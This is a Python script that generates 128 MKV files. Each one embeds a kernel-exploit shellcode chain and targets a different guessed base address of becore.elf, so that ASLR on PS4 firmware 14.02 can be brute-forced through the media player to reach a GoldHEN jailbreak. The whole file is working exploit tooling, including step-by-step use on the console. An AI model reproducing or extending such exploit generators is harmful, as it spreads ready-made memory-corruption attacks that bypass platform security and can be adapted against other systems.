#!/usr/bin/env python3
"""
gen_bruteforce.py — Generate N MKV files for ASLR bruteforce of becore.elf base.

Each file tries a different base address for becore.elf.
becore.elf is estimated to load in 0x80000000-0x90000000 at 2MB alignment.

Usage:
  python gen_bruteforce.py [start_base_hex] [step_hex] [count]

  Default: start=0x80000000, step=0x200000, count=128

  With known 14.02 base (from get_becore_base.py):
    python gen_bruteforce.py 0x802bc000 0x200000 32

Output: D:/Jailbreak/brute_000.mkv ... brute_127.mkv
        D:/Jailbreak/brute_index.txt  — maps filename to base addr

Workflow on PS4:
  1. Copy all brute_*.mkv files to USB
  2. Open media player, play brute_000.mkv, watch for jailbreak
  3. If nothing: play brute_001.mkv, etc.
  4. Success = GoldHEN splash screen appears (or screen flash / crash-to-XMB then reboot works)

Note: PS4 ASLR is seeded per-BOOT — same boot, same base address.
      You don't need to reboot between attempts.
"""

import sys
import os
import shutil
sys.path.insert(0, os.path.dirname(__file__))

from exploit_gen2 import build_mkv, CALL_RBX_OFF

try:
    from kern_exploit_sc import get_stage2_shellcode
    SC = get_stage2_shellcode()
    print(f'[*] shellcode: kernel exploit chain ({len(SC)} bytes)')
except Exception as e:
    from exploit_gen2 import build_stage2_shellcode_simple
    SC = build_stage2_shellcode_simple()
    print(f'[!] fallback shellcode ({len(SC)} bytes): {e}')

DEFAULT_START = 0x80000000
DEFAULT_STEP  = 0x200000
DEFAULT_COUNT = 128

def main():
    start = int(sys.argv[1], 16) if len(sys.argv) > 1 else DEFAULT_START
    step  = int(sys.argv[2], 16) if len(sys.argv) > 2 else DEFAULT_STEP
    count = int(sys.argv[3])     if len(sys.argv) > 3 else DEFAULT_COUNT

    # Align start to step boundary
    start = (start // step) * step

    outdir = 'D:\\Jailbreak\\brute' if os.path.exists('D:\\') else 'brute_mkv'
    os.makedirs(outdir, exist_ok=True)

    index_path = os.path.join(outdir, 'brute_index.txt')
    index_lines = []

    print(f'[*] Generating {count} MKV files in {outdir}')
    print(f'[*] Base range: 0x{start:x} .. 0x{start + (count-1)*step:x}  (step=0x{step:x})')

    for i in range(count):
        base = start + i * step
        vtable14 = base + CALL_RBX_OFF
        mkv = build_mkv(SC, vtable14)
        fname = f'brute_{i:03d}.mkv'
        path  = os.path.join(outdir, fname)
        with open(path, 'wb') as f:
            f.write(mkv)
        index_lines.append(f'{fname}  base=0x{base:016x}  vtable14=0x{vtable14:016x}')
        if i % 16 == 0:
            print(f'  [{i:3d}/{count}] 0x{base:x} -> {fname}')

    with open(index_path, 'w') as f:
        f.write('\n'.join(index_lines) + '\n')

    print(f'[+] Done. Index: {index_path}')
    print()
    print('Tip: start from the middle of the range and work outward.')
    mid = count // 2
    print(f'  Suggested order: {mid}, {mid+1}, {mid-1}, {mid+2}, {mid-2}, ...')

if __name__ == '__main__':
    main()
